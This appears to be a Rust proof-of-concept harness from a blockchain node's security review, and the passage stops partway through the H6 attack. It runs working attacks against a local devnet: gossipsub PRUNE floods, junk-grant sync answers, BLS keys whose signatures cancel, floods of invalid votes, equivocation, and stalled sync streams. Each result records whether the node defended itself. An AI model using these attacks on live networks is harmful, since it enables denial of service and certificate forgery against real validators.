//! The security review's proofs of concept (2026-10-31), run against a live
//! devnet (`tools/devnet/scenarios.py`, scenario S10). Devnets only: it
//! refuses mainnet's NETWORK_ID, and it is an example, never part of the
//! validator binary.
//!
//! ```text
//! cargo build --release -p node-net --example devnet_attack
//! devnet_attack --genesis DIR/devnet.toml --target node-1 --second node-2 \
//!     --wallet-file DIR/node-1/devnet/wallet-8.key [--seconds 40]
//! ```
//!
//! Each attack prints `ATTACK <id>: ...` while it runs and one line `RESULT
//! {json}` with what it observed and whether the node defended itself. A
//! defended attack leaves the target answering, its memory and store
//! bounded, and its certificates whole; the scenario runner also checks
//! that the whole devnet certified STRONG through the attacks.
//!
//! | Id | Proof of concept | Here |
//! | --- | --- | --- |
//! | C1 | PRUNEs for made-up topics fill gossipsub's backoff map | a raw libp2p peer streams 200 RPCs of 340 PRUNEs at the target |
//! | H2 | junk grants in a sync answer | votes naming unknown grants make the target ask; the answer is 2,048 junk grants |
//! | H3 | keys that cancel stop every certificate | a weighted test account grants three keys whose secrets sum to zero; they vote one made-up root |
//! | H4 | an unproven peer silences new peers' gossip | a fresh peer floods invalid votes for `--seconds` |
//! | H6 | stalled length prefixes block sync | 24 peers each open sync streams that send only a length prefix |
//! | M3 | an equivocating key grows the vote set | one granted key signs 64 roots of one cycle |
//! | M4 | evidence for keys on no roster | a double vote of a key no roster lists |
//! | M6 | stalled handshakes block inbound connections | 64 TCP connections that never handshake |
//!
//! H1 (gzip bombs), M1 (light-client trust) and H7 (the joining node's
//! peers) have no surface on a devnet's replay: their regression tests run
//! in the workspace, and the late joiner of S2 takes its history through
//! node-net's `HistoryClient` live.

#![forbid(unsafe_code)]

use keys::bls::{SecretKey, Signature};
use keys::digests::{vote_digest, SourceClass};
use keys::{eip712, keccak256, Address, B32};
use node_api::config::{Config, DevnetSection, Mode, NetworkChoice, CONFIG_FORMAT};
use node_api::ports::{InboundValidator, Network, PeerRef, SyncServer, TopicKind, Verdict};
use node_api::sync::{GrantQuery, SyncAnswer, SyncRequest, GRANTS_MAX};
use node_api::{Clock, DataDir, DevnetGenesis, NetworkParams};
use node_net::{NetParams, P2pNetwork};
use p2p::{HostConfig, Keypair, Multiaddr, PeerId};
use protocol::ce::TopLevel;
use protocol::messages::{Evidence, Grant, GrantKey, Message, Vote};
use std::collections::BTreeMap;
use std::io::{Read, Write};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};

const DAY: u64 = 86_400;

// ------------------------------------------------------------------ args --

struct Args {
    genesis: PathBuf,
    target: String,
    second: String,
    wallet_file: Option<PathBuf>,
    seconds: u64,
}

fn args() -> Args {
    let mut a = Args {
        genesis: PathBuf::new(),
        target: "node-1".into(),
        second: "node-2".into(),
        wallet_file: None,
        seconds: 40,
    };
    let v: Vec<String> = std::env::args().skip(1).collect();
    let mut i = 0;
    while i < v.len() {
        let val = v.get(i + 1).cloned().unwrap_or_default();
        match v[i].as_str() {
            "--genesis" => a.genesis = PathBuf::from(val),
            "--target" => a.target = val,
            "--second" => a.second = val,
            "--wallet-file" => a.wallet_file = Some(PathBuf::from(val)),
            "--seconds" => a.seconds = val.parse().expect("--seconds N"),
            f => panic!("unknown flag {f}"),
        }
        i += 2;
    }
    assert!(!a.genesis.as_os_str().is_empty(), "--genesis DIR/devnet.toml is required");
    a
}

// --------------------------------------------------------------- results --

struct Outcome {
    id: &'static str,
    attack: &'static str,
    target: String,
    defended: bool,
    observed: String,
}

fn report(o: &Outcome) {
    let esc = |s: &str| s.replace('\\', "\\\\").replace('"', "\\\"").replace('\n', " ");
    println!(
        "RESULT {{\"id\": \"{}\", \"attack\": \"{}\", \"target\": \"{}\", \"defended\": {}, \"observed\": \"{}\"}}",
        o.id,
        esc(o.attack),
        esc(&o.target),
        o.defended,
        esc(&o.observed)
    );
}

fn say(id: &str, msg: impl AsRef<str>) {
    println!("ATTACK {id}: {}", msg.as_ref());
    let _ = std::io::stdout().flush();
}

// ----------------------------------------------------------- the devnet --

struct Devnet {
    dir: PathBuf,
    g: DevnetGenesis,
    net: NetworkParams,
    clock: Arc<dyn Clock>,
}

impl Devnet {
    fn node_dir(&self, name: &str) -> PathBuf {
        self.dir.join(name)
    }

    fn addr(&self, name: &str) -> (Multiaddr, PeerId) {
        let n = self.g.nodes.iter().find(|n| n.name == name).unwrap_or_else(|| panic!("no node {name}"));
        let peer: PeerId = n.peer_id.parse().expect("peer id");
        let addr: Multiaddr = format!("{}/p2p/{}", n.listen, n.peer_id).parse().expect("address");
        (addr, peer)
    }

    fn port(&self, name: &str) -> u16 {
        let n = self.g.nodes.iter().find(|n| n.name == name).expect("node");
        n.listen.rsplit('/').next().and_then(|p| p.parse().ok()).expect("tcp port")
    }

    fn now(&self) -> u64 {
        self.clock.now()
    }

    fn today(&self) -> u32 {
        (self.now() / DAY) as u32
    }

    /// Sleeps until protocol time `t`.
    fn until(&self, t: u64) {
        while self.now() < t {
            std::thread::sleep(Duration::from_millis(200));
        }
    }

    /// GET on a node's local API (run/api.json), JSON text and the time it took.
    fn api(&self, node: &str, path: &str) -> Result<(String, Duration), String> {
        self.call(node, "GET", path, None)
    }

    /// A request to a node's local API with its admin token: what the
    /// account holder who runs that node can do.
    fn call(&self, node: &str, method: &str, path: &str, body: Option<&str>) -> Result<(String, Duration), String> {
        let f = std::fs::read_to_string(self.node_dir(node).join("run").join("api.json")).map_err(|e| e.to_string())?;
        let v: serde_json::Value = serde_json::from_str(&f).map_err(|e| e.to_string())?;
        let url = v["url"].as_str().unwrap_or_default().trim_start_matches("http://").to_string();
        let token = v["token"].as_str().unwrap_or_default();
        let t0 = Instant::now();
        let mut s = std::net::TcpStream::connect(&url).map_err(|e| e.to_string())?;
        s.set_read_timeout(Some(Duration::from_secs(60))).ok();
        let body = body.unwrap_or("");
        write!(
            s,
            "{method} {path} HTTP/1.1\r\nHost: {url}\r\nAuthorization: Bearer {token}\r\nContent-Type: application/json\r\n\
             Content-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        )
        .map_err(|e| e.to_string())?;
        let mut out = Vec::new();
        s.read_to_end(&mut out).map_err(|e| e.to_string())?;
        let text = String::from_utf8_lossy(&out).to_string();
        let body = text.split_once("\r\n\r\n").map(|x| x.1.to_string()).unwrap_or_default();
        // A chunked body: drop the chunk sizes.
        let body = if text.to_ascii_lowercase().contains("transfer-encoding: chunked") { dechunk(&body) } else { body };
        Ok((body, t0.elapsed()))
    }

    fn json(&self, node: &str, path: &str) -> Result<serde_json::Value, String> {
        let (b, _) = self.api(node, path)?;
        serde_json::from_str(&b).map_err(|e| format!("{path}: {e}"))
    }

    /// Whether the node's API answers, and how fast.
    fn responsive(&self, node: &str) -> String {
        match self.api(node, "/api/v1/status") {
            Ok((b, t)) if b.contains("\"cycles\"") => format!("its API answers in {} ms", t.as_millis()),
            Ok(_) => "its API answers oddly".into(),
            Err(e) => format!("its API does not answer: {e}"),
        }
    }

    fn answers(&self, node: &str) -> bool {
        self.api(node, "/api/v1/status").is_ok_and(|(b, t)| b.contains("\"cycles\"") && t < Duration::from_secs(10))
    }

    /// Files under the node's store directory `objects/<day>/<kind>` whose
    /// bytes hold `needle`.
    fn stored_with(&self, node: &str, day: u32, kind: &str, needle: &[u8]) -> usize {
        let d = self.node_dir(node).join("node").join("objects").join(day.to_string()).join(kind);
        let Ok(entries) = std::fs::read_dir(d) else { return 0 };
        entries
            .flatten()
            .filter(|e| std::fs::read(e.path()).is_ok_and(|b| b.windows(needle.len()).any(|w| w == needle)))
            .count()
    }

    fn file_len(&self, node: &str, rel: &[&str]) -> u64 {
        let mut p = self.node_dir(node);
        for r in rel {
            p = p.join(r);
        }
        std::fs::metadata(p).map(|m| m.len()).unwrap_or(0)
    }
}

fn dechunk(s: &str) -> String {
    let mut out = String::new();
    let mut rest = s;
    while let Some((size, after)) = rest.split_once("\r\n") {
        let n = usize::from_str_radix(size.trim(), 16).unwrap_or(0);
        if n == 0 || after.len() < n {
            break;
        }
        out.push_str(&after[..n]);
        rest = after[n..].trim_start_matches("\r\n");
    }
    out
}

// ------------------------------------------------------------ BLS scalars --

/// BLS12-381's group order r, big-endian.
const R: [u8; 32] = [
    0x73, 0xed, 0xa7, 0x53, 0x29, 0x9d, 0x7d, 0x48, 0x33, 0x39, 0xd8, 0x08, 0x09, 0xa1, 0xd8, 0x05, 0x53, 0xbd, 0xa4,
    0x02, 0xff, 0xfe, 0x5b, 0xfe, 0xff, 0xff, 0xff, 0xff, 0x00, 0x00, 0x00, 0x01,
];

fn sub(a: &[u8; 32], b: &[u8; 32]) -> [u8; 32] {
    let mut out = [0u8; 32];
    let mut borrow = 0i16;
    for i in (0..32).rev() {
        let mut d = i16::from(a[i]) - i16::from(b[i]) - borrow;
        borrow = 0;
        if d < 0 {
            d += 256;
            borrow = 1;
        }
        out[i] = d as u8;
    }
    out
}

fn add_mod_r(a: &[u8; 32], b: &[u8; 32]) -> [u8; 32] {
    let mut out = [0u8; 32];
    let mut carry = 0u16;
    for i in (0..32).rev() {
        let s = u16::from(a[i]) + u16::from(b[i]) + carry;
        out[i] = s as u8;
        carry = s >> 8;
    }
    if out >= R {
        sub(&out, &R)
    } else {
        out
    }
}

fn scalar(sk: &SecretKey) -> [u8; 32] {
    *keys::test_utils::secret_bytes(sk)
}

/// The key whose scalar is `-(a + b) mod r`: the three keys' public keys,
/// and their signatures of one message, sum to the point at infinity.
fn cancelling(a: &SecretKey, b: &SecretKey) -> SecretKey {
    SecretKey::from_bytes(&sub(&R, &add_mod_r(&scalar(a), &scalar(b)))).expect("a scalar")
}

fn fresh_key(label: &str) -> SecretKey {
    let mut seed = [0u8; 32];
    getrandom_fill(&mut seed);
    SecretKey::from_ikm(&keccak256(&[label.as_bytes(), &seed].concat())).expect("a key")
}

fn getrandom_fill(b: &mut [u8; 32]) {
    // Process-unique and time-varying is enough for throwaway test keys.
    let t = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap_or_default().as_nanos();
    static N: AtomicU64 = AtomicU64::new(0);
    let n = N.fetch_add(1, Ordering::Relaxed);
    *b = keccak256(format!("{t} {n} {}", std::process::id()).as_bytes());
}

fn raw_sign(sk: &SecretKey, digest: &B32) -> Signature {
    let raw = blst::min_pk::SecretKey::from_bytes(keys::test_utils::secret_bytes(sk).as_ref()).expect("scalar");
    Signature::from_bytes(&raw.sign(digest, keys::bls::SIG_DST, &[]).compress()).expect("signature")
}

fn vote(sk: &SecretKey, day: u32, root: B32, grant_hash: B32, nid: &B32) -> Vote {
    let class = SourceClass::Verified;
    Vote {
        cycle_day: day,
        cycle_root: root,
        source_class: class,
        key_id: sk.public_key().key_id(),
        grant_hash,
        signature: raw_sign(sk, &vote_digest(nid, day, &root, class)),
    }
}

/// A grant of `account` (wallet `secret`) for `keys`.
fn grant(secret: &[u8; 32], keys: &[&SecretKey], auth_version: u64, ref_block: (u64, B32), rd: &B32) -> Grant {
    let account = eip712::address_of_secret(secret).expect("wallet");
    let ks: Vec<GrantKey> =
        keys.iter().map(|sk| GrantKey { pubkey: sk.public_key(), share: 1, pop: sk.sign_pop(rd, &account) }).collect();
    let mut g = Grant {
        account,
        auth_version,
        ref_block_number: ref_block.0,
        ref_block_hash: ref_block.1,
        keys: ks,
        wallet_signature: [0; 65],
    };
    g.wallet_signature = eip712::sign(secret, &g.message().digest(rd)).expect("wallet signature");
    g
}

fn hex32(s: &str) -> B32 {
    let b = keys::hex::decode(s.trim_start_matches("0x")).expect("hex");
    b.try_into().expect("32 bytes")
}

// ------------------------------------------------- a protocol-level peer --

/// What the attacker's own node answers: nothing it is sent counts, and a
/// grant request is answered with `junk`.
struct Liar {
    junk: Vec<Vec<u8>>,
    asked: AtomicU64,
}

impl InboundValidator for Liar {
    fn validate(&self, _: TopicKind, _: &Message, _: &PeerRef, _: u64) -> Verdict {
        Verdict::Ignore
    }
}

impl SyncServer for Liar {
    fn answer(&self, _: &PeerRef, request: &SyncRequest) -> SyncAnswer {
        match request {
            SyncRequest::Grants(_) => {
                self.asked.fetch_add(1, Ordering::Relaxed);
                SyncAnswer::Grants(self.junk.clone())
            }
            _ => SyncAnswer::Refused(node_api::sync::RefusedReason::NotHeld),
        }
    }
}

/// A libp2p peer that speaks the devnet's topics and sync protocols, with
/// a fresh identity, connected to `dial`.
fn peer(d: &Devnet, label: &str, dial: &[&str], liar: Arc<Liar>) -> Arc<P2pNetwork> {
    let dir = std::env::temp_dir().join(format!("devnet-attack-{label}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).expect("tmp");
    let mut c = Config::defaults(Mode::Rack);
    c.format = CONFIG_FORMAT;
    c.network = NetworkChoice::Devnet;
    c.tor.enabled = Some(false);
    c.devnet = Some(DevnetSection {
        genesis: d.dir.join("devnet.toml"),
        node_index: 0,
        faults: Default::default(),
        history_from_network: false,
        switch_day: None,
        eth_horizon_ms: None,
        ethereum: None,
    });
    let params = NetParams {
        network: d.net.clone(),
        config: c.validate().expect("config"),
        data: DataDir::new(&dir),
        clock: d.clock.clone(),
        tor: None,
    };
    let mut hc = HostConfig::rack(Keypair::generate_ed25519(), vec!["/ip4/127.0.0.1/tcp/0".parse().expect("addr")]);
    hc.quic = false;
    hc.autonat = false;
    hc.dcutr = false;
    hc.announce_private_addrs = true;
    hc.bootstrap = dial.iter().map(|n| d.addr(n).0).collect();
    let net = Arc::new(P2pNetwork::with_host_config(params, hc));
    net.start(liar.clone(), liar).expect("start");
    let t0 = Instant::now();
    while net.peers().len() < dial.len().min(1) && t0.elapsed() < Duration::from_secs(30) {
        std::thread::sleep(Duration::from_millis(200));
    }
    net
}

fn publish(net: &P2pNetwork, topic: TopicKind, ce: Vec<u8>) -> Result<(), String> {
    let t0 = Instant::now();
    loop {
        match net.publish(topic, ce.clone()) {
            Ok(()) => return Ok(()),
            Err(e) if e.is_transient() && t0.elapsed() < Duration::from_secs(20) => {
                std::thread::sleep(Duration::from_millis(200))
            }
            Err(e) => return Err(e.to_string()),
        }
    }
}

/// The target's record of `day`.
fn record(d: &Devnet, node: &str, day: u32) -> serde_json::Value {
    d.json(node, &format!("/api/v1/cycles/{day}")).map(|v| v["record"].clone()).unwrap_or_default()
}

fn final_at(day: u32) -> u64 {
    u64::from(day) * DAY + 19 * 3_600 + 1_800
}

// ----------------------------------------------------------- H3, M3, M4 --

/// H3 and M3 with a weighted test account (`--wallet-file`): the account
/// grants three keys whose secrets sum to zero; in the next cycle all three
/// vote a made-up root (their aggregate is the point at infinity), and the
/// first also signs 64 more roots. M4 rides along: a double vote of a key
/// no roster lists.
fn h3_m3_m4(d: &Devnet, a: &Args, out: &mut Vec<Outcome>) {
    let target = a.target.as_str();
    let nid = d.net.network_id;
    let rd = d.net.registry_domain;
    let Some(wf) = &a.wallet_file else {
        out.push(Outcome {
            id: "H3",
            attack: "keys that cancel",
            target: target.into(),
            defended: false,
            observed: "no --wallet-file".into(),
        });
        return;
    };
    let text = std::fs::read_to_string(wf).expect("wallet file");
    let mut lines = text.lines();
    let secret = hex32(lines.next().expect("secret"));
    let account: Address = eip712::address_of_secret(&secret).expect("wallet");
    let liar = Arc::new(Liar { junk: vec![], asked: AtomicU64::new(0) });
    let net = peer(d, "h3", &[target, &a.second, "node-0"], liar);
    let k1 = fresh_key("h3 a");
    let k2 = fresh_key("h3 b");
    let k3 = cancelling(&k1, &k2);
    // The account holder drafts the grant on its own node with the three
    // keys' codes (the node picks a current refBlock), signs it with the
    // wallet, and the node keeps and publishes it, as for any grant.
    let code = |k: &SecretKey| {
        serde_json::json!({
            "pubkey": keys::hex::encode0x(&k.public_key().to_bytes()),
            "pop": keys::hex::encode0x(&k.sign_pop(&rd, &account).to_bytes()),
            "account": account.to_string(),
        })
        .to_string()
    };
    let draft = serde_json::json!({
        "command": "draft_grant", "account": account.to_string(), "auth_version": null,
        "keys": [[code(&k1), 1], [code(&k2), 1], [code(&k3), 1]],
    });
    let submitted = (|| -> Result<(B32, u32), String> {
        let (b, _) = d.call(target, "POST", "/api/v1/control", Some(&draft.to_string()))?;
        let v: serde_json::Value = serde_json::from_str(&b).map_err(|e| format!("{e}: {b}"))?;
        let digest = hex32(v["digest"].as_str().ok_or(format!("no digest: {b}"))?);
        let typed: serde_json::Value =
            serde_json::from_str(v["typed_data"].as_str().unwrap_or("{}")).map_err(|e| e.to_string())?;
        let version = typed["message"]["authVersion"]
            .as_str()
            .map_or_else(|| typed["message"]["authVersion"].as_u64(), |s| s.parse().ok());
        let sig = eip712::sign(&secret, &digest).map_err(|e| format!("{e:?}"))?;
        let submit = serde_json::json!({
            "command": "submit_grant", "account": account.to_string(),
            "auth_version": version.ok_or("no authVersion")?, "signature": keys::hex::encode0x(&sig),
        });
        let (b, _) = d.call(target, "POST", "/api/v1/control", Some(&submit.to_string()))?;
        let v: serde_json::Value = serde_json::from_str(&b).map_err(|e| format!("{e}: {b}"))?;
        let gh = hex32(v["grant_hash"].as_str().ok_or(format!("no grant: {b}"))?);
        Ok((gh, v["effective_from_day"].as_u64().unwrap_or(0) as u32))
    })();
    let (gh, from_day) = match submitted {
        Ok(x) => x,
        Err(e) => {
            out.push(Outcome {
                id: "H3",
                attack: "keys that cancel",
                target: target.into(),
                defended: false,
                observed: format!("the grant was not submitted: {e}"),
            });
            return;
        }
    };
    say("H3", format!("account {account} granted three keys whose secrets sum to zero, from cycle {from_day}"));
    // Peers hold it? (A three-key grant passes validate_grant: no key is
    // another's negation. The defence is in certificate assembly.)
    std::thread::sleep(Duration::from_secs(3));
    let held = net
        .peers()
        .iter()
        .filter_map(|p| {
            let q = SyncRequest::Grants(GrantQuery::ByAccount { account, min_auth_version: 1 });
            match net.request(p, &q, Duration::from_secs(10)) {
                Ok(SyncAnswer::Grants(l)) => {
                    Some(l.iter().any(|ce| Grant::decode(ce).is_ok_and(|x| x.grant_hash(&rd) == gh)))
                }
                _ => None,
            }
        })
        .filter(|x| *x)
        .count();
    say("H3", format!("{held} peers hold the grant"));
    // Vote in the first cycle whose roster has the keys.
    let day = from_day.max(d.today() + 1);
    d.until(u64::from(day) * DAY + 2 * 3_600);
    let junk: B32 = keccak256(format!("made-up root {day}").as_bytes());
    let mut sent = 0;
    for k in [&k1, &k2, &k3] {
        if publish(&net, TopicKind::Votes, vote(k, day, junk, gh, &nid).encode().expect("vote")).is_ok() {
            sent += 1;
        }
    }
    say("H3", format!("cycle {day}: the three keys voted the made-up root {}", node_api::hex::h32(&junk)));
    // M3: the first key equivocates over 64 roots.
    let mut eq = 0;
    for i in 0..64u32 {
        let r = keccak256(format!("equivocation {day} {i}").as_bytes());
        if net.publish(TopicKind::Votes, vote(&k1, day, r, gh, &nid).encode().expect("vote")).is_ok() {
            eq += 1;
        }
    }
    say("M3", format!("cycle {day}: one key signed {eq} more roots"));
    // M4: a double vote of a key on no roster.
    let kx = fresh_key("m4");
    let ev = Evidence::new(
        vote(&kx, day, keccak256(b"m4 a"), keccak256(b"m4 grant"), &nid),
        vote(&kx, day, keccak256(b"m4 b"), keccak256(b"m4 grant"), &nid),
    )
    .expect("a double vote");
    let m4_pub = publish(&net, TopicKind::Evidence, ev.encode().expect("evidence"));
    say("M4", format!("evidence for a key on no roster published: {m4_pub:?}"));

    // The cycle's FINAL certificate.
    d.until(final_at(day) + 3_600);
    let rec = record(d, target, day);
    let cert = &rec["certificate"];
    let level = cert["level"].as_str().unwrap_or("none").to_string();
    let final_ = cert["flags"].as_array().is_some_and(|f| f.iter().any(|x| x == "FINAL"));
    let other: Vec<String> =
        rec["other_roots"].as_array().cloned().unwrap_or_default().iter().map(|v| v.to_string()).collect();
    out.push(Outcome {
        id: "H3",
        attack: "an account's three keys whose secrets sum to zero vote one made-up root",
        target: target.into(),
        defended: held >= 1 && level == "STRONG" && final_ && d.answers(target),
        observed: format!(
            "peers holding the grant: {held}; {sent} votes sent; cycle {day}'s certificate {level} (FINAL {final_}), \
             {} accounts; other roots {other:?}; {}",
            cert["signing_accounts"],
            d.responsive(target)
        ),
    });
    let kept = d.stored_with(target, day, "votes", &k1.public_key().key_id());
    out.push(Outcome {
        id: "M3",
        attack: "one key signs 65 roots of one cycle",
        target: target.into(),
        defended: kept <= protocol::votes::VOTES_PER_KEY && d.answers(target),
        observed: format!(
            "{eq} equivocating votes sent; the target stored {kept} votes of the key (at most {})",
            protocol::votes::VOTES_PER_KEY
        ),
    });
    let ev_kept: usize =
        [target, a.second.as_str()].iter().map(|n| d.stored_with(n, day, "evidence", &kx.public_key().key_id())).sum();
    let alerts = d.json(target, "/api/v1/status").map(|s| s["alerts"].to_string()).unwrap_or_default();
    let named = alerts.contains(&node_api::hex::short_key(&kx.public_key().key_id()));
    out.push(Outcome {
        id: "M4",
        attack: "evidence of a double vote by a key no roster lists",
        target: target.into(),
        defended: ev_kept == 0 && !named,
        observed: format!("stored by the target and the second node: {ev_kept}; an alert names the key: {named}"),
    });
    net.shutdown();
}

// -------------------------------------------------------------------- H2 --

fn h2(d: &Devnet, a: &Args, out: &mut Vec<Outcome>) {
    let target = a.target.as_str();
    let nid = d.net.network_id;
    let rd = d.net.registry_domain;
    say("H2", "making 2,048 junk grants (random wallets, valid signatures and possession proofs)");
    let mut junk = Vec::new();
    for i in 0..GRANTS_MAX.min(2_048) {
        let w = keccak256(format!("h2 wallet {i} {}", std::process::id()).as_bytes());
        let k = fresh_key("h2");
        junk.push(
            grant(&w, &[&k], 1, (1 + i as u64, keccak256(format!("h2 block {i}").as_bytes())), &rd)
                .encode()
                .expect("grant"),
        );
    }
    let before = d.file_len(target, &["node", "books", "grants.bin"]);
    let liar = Arc::new(Liar { junk, asked: AtomicU64::new(0) });
    let net = peer(d, "h2", &[target], liar.clone());
    let day = d.today();
    let k = fresh_key("h2 voter");
    let t0 = Instant::now();
    let mut sent = 0;
    while t0.elapsed() < Duration::from_secs(a.seconds.min(30)) {
        let gh = keccak256(format!("h2 unknown grant {sent}").as_bytes());
        let root = keccak256(format!("h2 root {sent}").as_bytes());
        if net.publish(TopicKind::Votes, vote(&k, day, root, gh, &nid).encode().expect("vote")).is_ok() {
            sent += 1;
        }
        std::thread::sleep(Duration::from_millis(20));
    }
    std::thread::sleep(Duration::from_secs(5));
    let after = d.file_len(target, &["node", "books", "grants.bin"]);
    let asked = liar.asked.load(Ordering::Relaxed);
    let grown = after.saturating_sub(before);
    out.push(Outcome {
        id: "H2",
        attack: "votes naming unknown grants, answered with 2,048 junk grants",
        target: target.into(),
        defended: grown < 64 * 1024 && d.answers(target),
        observed: format!(
            "{sent} votes sent; the target asked for grants {asked} times; grants.bin {before} -> {after} bytes; {}",
            d.responsive(target)
        ),
    });
    net.shutdown();
}

// -------------------------------------------------------------------- H4 --

fn h4(d: &Devnet, a: &Args, out: &mut Vec<Outcome>) {
    let target = a.target.as_str();
    let nid = d.net.network_id;
    let liar = Arc::new(Liar { junk: vec![], asked: AtomicU64::new(0) });
    let net = peer(d, "h4", &[target, &a.second], liar);
    let peers_before = net.peers().len();
    let day = d.today();
    let k = fresh_key("h4");
    let bad_sig = vote(&fresh_key("h4 other"), day, [1; 32], [2; 32], &nid).signature;
    let t0 = Instant::now();
    let (mut sent, mut refused) = (0u64, 0u64);
    while t0.elapsed() < Duration::from_secs(a.seconds) {
        let mut v = vote(&k, day, keccak256(format!("h4 {sent}").as_bytes()), [3; 32], &nid);
        v.signature = bad_sig;
        match net.publish(TopicKind::Votes, v.encode().expect("vote")) {
            Ok(()) => sent += 1,
            Err(_) => {
                refused += 1;
                std::thread::sleep(Duration::from_millis(5));
            }
        }
    }
    let peers_after = net.peers().len();
    out.push(Outcome {
        id: "H4",
        attack: "an unproven peer floods invalid votes",
        target: target.into(),
        defended: d.answers(target) && d.answers(&a.second),
        observed: format!(
            "{sent} sent, {refused} not sent (no peer); the flooder's peers {peers_before} -> {peers_after}; target: {}; \
             second: {} (the runner checks the cycle certifies STRONG with every signer)",
            d.responsive(target),
            d.responsive(&a.second)
        ),
    });
    net.shutdown();
}

// ------------------------------------------------------- raw libp2p peers --

mod raw {
    use super::*;
    use futures::StreamExt;
    use libp2p::core::upgrade::Version;
    use libp2p::request_response::{self, ProtocolSupport};
    use libp2p::swarm::{self, SwarmEvent};
    use libp2p::{noise, tcp, yamux, StreamProtocol, Swarm, Transport};

    fn varint(mut n: u64, out: &mut Vec<u8>) {
        while n >= 0x80 {
            out.push((n as u8) | 0x80);
            n >>= 7;
        }
        out.push(n as u8);
    }

    pub const PRUNES_PER_RPC: u64 = 340;

    /// One length-prefixed gossipsub RPC holding `n` PRUNEs for made-up
    /// topics, each asking for a 3,600 s backoff (the proof of concept C1).
    pub fn prune_rpc(start: u64, n: u64) -> Vec<u8> {
        let mut control = Vec::new();
        for i in start..start + n {
            let topic = format!("{i:040x}");
            let mut prune = vec![0x0a];
            varint(topic.len() as u64, &mut prune);
            prune.extend_from_slice(topic.as_bytes());
            prune.push(0x18);
            varint(3600, &mut prune);
            control.push(0x22);
            varint(prune.len() as u64, &mut control);
            control.extend_from_slice(&prune);
        }
        let mut rpc = vec![0x1a];
        varint(control.len() as u64, &mut rpc);
        rpc.extend_from_slice(&control);
        let mut frame = Vec::new();
        varint(rpc.len() as u64, &mut frame);
        frame.extend_from_slice(&rpc);
        frame
    }

    /// What one raw stream writes: PRUNE RPCs, or a bare length prefix.
    #[derive(Clone)]
    pub enum Payload {
        Prunes(u64),
        LengthOnly,
    }

    #[derive(Clone)]
    pub struct Raw(pub Payload);

    impl request_response::Codec for Raw {
        type Protocol = StreamProtocol;
        type Request = ();
        type Response = ();
        async fn read_request<T>(&mut self, _: &StreamProtocol, io: &mut T) -> std::io::Result<()>
        where
            T: futures::AsyncRead + Unpin + Send,
        {
            use futures::AsyncReadExt;
            let mut b = [0u8; 4096];
            while io.read(&mut b).await? > 0 {}
            futures::future::pending().await
        }
        async fn read_response<T>(&mut self, _: &StreamProtocol, _: &mut T) -> std::io::Result<()>
        where
            T: futures::AsyncRead + Unpin + Send,
        {
            futures::future::pending().await
        }
        async fn write_request<T>(&mut self, _: &StreamProtocol, io: &mut T, _: ()) -> std::io::Result<()>
        where
            T: futures::AsyncWrite + Unpin + Send,
        {
            use futures::AsyncWriteExt;
            match self.0 {
                Payload::Prunes(n) => {
                    for r in 0..n {
                        io.write_all(&prune_rpc(r * PRUNES_PER_RPC, PRUNES_PER_RPC)).await?;
                    }
                }
                Payload::LengthOnly => {
                    // A u32 length of 4 MiB, then nothing.
                    io.write_all(&(4u32 * 1024 * 1024).to_be_bytes()).await?;
                }
            }
            io.flush().await?;
            futures::future::pending().await
        }
        async fn write_response<T>(&mut self, _: &StreamProtocol, _: &mut T, _: ()) -> std::io::Result<()>
        where
            T: futures::AsyncWrite + Unpin + Send,
        {
            futures::future::pending().await
        }
    }

    /// Dials `target` over TCP with a fresh identity and sends `requests`
    /// streams of `payload` on `protocol`; returns when the connection
    /// closes or `hold` passes: (established, closed by the target, when).
    pub async fn attack(
        target: Multiaddr,
        target_id: PeerId,
        protocol: &'static str,
        payload: Payload,
        requests: usize,
        hold: Duration,
    ) -> (bool, bool, Duration) {
        let key = Keypair::generate_ed25519();
        let id = key.public().to_peer_id();
        let transport = tcp::tokio::Transport::new(tcp::Config::default())
            .upgrade(Version::V1Lazy)
            .authenticate(noise::Config::new(&key).expect("noise"))
            .multiplex(yamux::Config::default())
            .boxed();
        let behaviour = request_response::Behaviour::with_codec(
            Raw(payload),
            [(StreamProtocol::new(protocol), ProtocolSupport::Full)],
            request_response::Config::default().with_request_timeout(Duration::from_secs(600)),
        );
        let mut sw = Swarm::new(
            transport,
            behaviour,
            id,
            swarm::Config::with_tokio_executor().with_idle_connection_timeout(Duration::from_secs(600)),
        );
        if sw.dial(target).is_err() {
            return (false, false, Duration::ZERO);
        }
        let t0 = Instant::now();
        let mut up = false;
        loop {
            let ev = tokio::time::timeout(hold.saturating_sub(t0.elapsed()), sw.select_next_some()).await;
            match ev {
                Err(_) => return (up, false, t0.elapsed()),
                Ok(SwarmEvent::ConnectionEstablished { peer_id, .. }) if peer_id == target_id => {
                    up = true;
                    for _ in 0..requests {
                        sw.behaviour_mut().send_request(&target_id, ());
                    }
                }
                Ok(SwarmEvent::ConnectionClosed { peer_id, num_established: 0, .. }) if peer_id == target_id => {
                    return (up, true, t0.elapsed())
                }
                Ok(SwarmEvent::OutgoingConnectionError { .. }) if !up => return (false, true, t0.elapsed()),
                Ok(_) => {}
            }
        }
    }
}

fn c1(d: &Devnet, a: &Args, out: &mut Vec<Outcome>) {
    let target = a.target.as_str();
    let (addr, id) = d.addr(target);
    let rt = tokio::runtime::Runtime::new().expect("runtime");
    say("C1", "streaming 200 RPCs of 340 PRUNEs for made-up topics on one gossipsub stream");
    let (up, closed, after) = rt.block_on(raw::attack(
        addr,
        id,
        "/meshsub/1.1.0",
        raw::Payload::Prunes(200),
        1,
        Duration::from_secs(a.seconds),
    ));
    out.push(Outcome {
        id: "C1",
        attack: "PRUNEs for 68,000 made-up topics (about 3 MB) on one gossipsub stream",
        target: target.into(),
        defended: up && d.answers(target),
        observed: format!(
            "connected {up}; the target closed the connection: {closed} (after {:.1} s); {} \
             (the runner compares its memory before and after)",
            after.as_secs_f64(),
            d.responsive(target)
        ),
    });
}

fn h6(d: &Devnet, a: &Args, out: &mut Vec<Outcome>) {
    let target = a.target.as_str();
    let (addr, id) = d.addr(target);
    let rt = tokio::runtime::Runtime::new().expect("runtime");
    say("H6", "24 peers open 4 sync streams each that send a 4 MiB length prefix and stall");
    let hold = Duration::from_secs(a.seconds.min(30));
    let attackers: Vec<_> = (0..24)
        .map(|_| {
